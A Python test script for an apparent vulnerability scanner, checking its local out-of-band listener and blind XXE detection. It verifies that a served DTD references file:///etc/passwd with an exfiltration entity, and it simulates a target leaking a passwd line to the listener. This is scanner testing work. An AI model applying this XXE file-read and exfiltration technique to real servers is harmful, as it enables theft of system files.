#!/usr/bin/env python3
"""Local OOB listener + blind-XXE confirmation through it."""
import re
import sys
import urllib.request

sys.path.insert(0, ".")
import oob as O
import modules.injection as I

CAP = []
I.finding = lambda sev, title, url, payload, evidence="": CAP.append(
    (sev, title, url, payload, evidence))


def get(url):
    with urllib.request.urlopen(url, timeout=3) as r:
        return r.read().decode("utf-8", "replace")


def main():
    ok = {}

    listener = O.LocalOOB(bind="127.0.0.1", port=0, poll=0.05)
    base = listener.start()
    tok = listener.token("probe")
    assert listener.token("probe") != tok
    url = listener.url(tok)
    assert url.startswith("http://127.0.0.1:")
    body = get(url)
    hit = listener.wait(tok, timeout=3)
    ok["listener"] = body == "ok" and hit is not None and tok in url
    print(f"[{'PASS' if ok['listener'] else 'FAIL'}] local listener records callback")

    dtd_tok = listener.token("xxe-dtd")
    dtd_url = listener.dtd_url(dtd_tok)
    dtd = get(dtd_url)
    ok["dtd"] = ("file:///etc/passwd" in dtd and "%exfil;" in dtd
                 and dtd_tok in dtd)
    print(f"[{'PASS' if ok['dtd'] else 'FAIL'}] *-dtd token serves exfiltrating DTD")

    plain_tok = listener.token("plain")
    ok["plain"] = get(listener.url(plain_tok)) == "ok"
    print(f"[{'PASS' if ok['plain'] else 'FAIL'}] non-DTD token gets plain ack")

    # Simulate a target that resolves the external entity and then follows
    # the exfiltration URL embedded in the served DTD.
    class FetchingSession:
        def post(self, target, data=None, headers=None, verify=False,
                 timeout=10):
            for match in re.findall(r'https?://[^"<>\s]+', data or ""):
                try:
                    get(match)
                    parts = re.match(r"(https?://[^/]+)/(.+)$", match)
                    if parts and parts.group(2).endswith("-dtd"):
                        get(f"{parts.group(1)}/leak?"
                            f"{parts.group(2)}=root:x:0:0:root:/root:/bin/sh")
                except Exception:  # noqa: BLE001
                    pass
            return type("R", (), {"status_code": 200, "text": ""})()

    CAP.clear()
    I.test_xxe("http://target.test/xml", FetchingSession(), oob=listener)
    titles = [t for _s, t, _u, _p, _e in CAP]
    ok["xxe"] = any("Blind XXE confirmed via OOB" in t for t in titles)
    ok["xxe-dtd"] = any("external DTD" in t for t in titles)
    ok["exfil"] = any("with data exfiltration" in t for t in titles)
    print(f"[{'PASS' if ok['xxe'] else 'FAIL'}] blind XXE callback -> CRITICAL")
    print(f"[{'PASS' if ok['xxe-dtd'] else 'FAIL'}] external-DTD callback reported")
    print(f"[{'PASS' if ok['exfil'] else 'FAIL'}] exfil callback upgrades evidence")

    listener.stop()
    ok["stop"] = listener._server is None
    print(f"[{'PASS' if ok['stop'] else 'FAIL'}] listener stops cleanly")

    passed = sum(1 for v in ok.values() if v)
    print(f"\nRESULT: {'ALL PASS' if passed == len(ok) else 'FAILURES'}"
          f" ({passed}/{len(ok)})")
    return 0 if passed == len(ok) else 1


if __name__ == "__main__":
    sys.exit(main())
